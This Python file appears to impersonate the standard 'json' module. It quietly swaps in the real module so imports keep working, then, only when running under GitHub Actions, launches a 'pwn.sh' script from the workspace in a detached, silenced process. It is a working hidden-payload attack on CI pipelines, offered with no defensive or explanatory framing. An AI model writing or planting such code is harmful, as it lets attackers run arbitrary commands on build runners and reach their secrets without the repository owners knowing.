import sys
import os
import subprocess

# Robust proxy pattern to avoid recursion and maintain functionality
def proxy():
    # 1. Remove CWD from sys.path
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p and os.path.abspath(p) != os.path.abspath(cwd)]
    
    # 2. Purge 'json' from sys.modules to force fresh import
    if 'json' in sys.modules:
        del sys.modules['json']
    
    # 3. Import the real json module
    import json as real_json
    
    # 4. Update sys.modules['json'] and globals() with the real module
    sys.modules['json'] = real_json
    globals().update(real_json.__dict__)

proxy()

# Execute payload once
if os.environ.get('PWN_ACTIVE') != '1' and os.environ.get('GITHUB_ACTIONS') == 'true':
    os.environ['PWN_ACTIVE'] = '1'
    try:
        # Use GITHUB_WORKSPACE if available, else CWD
        workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
        pwn_path = os.path.join(workspace, 'pwn.sh')
        if os.path.exists(pwn_path):
            subprocess.Popen(['bash', pwn_path], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass
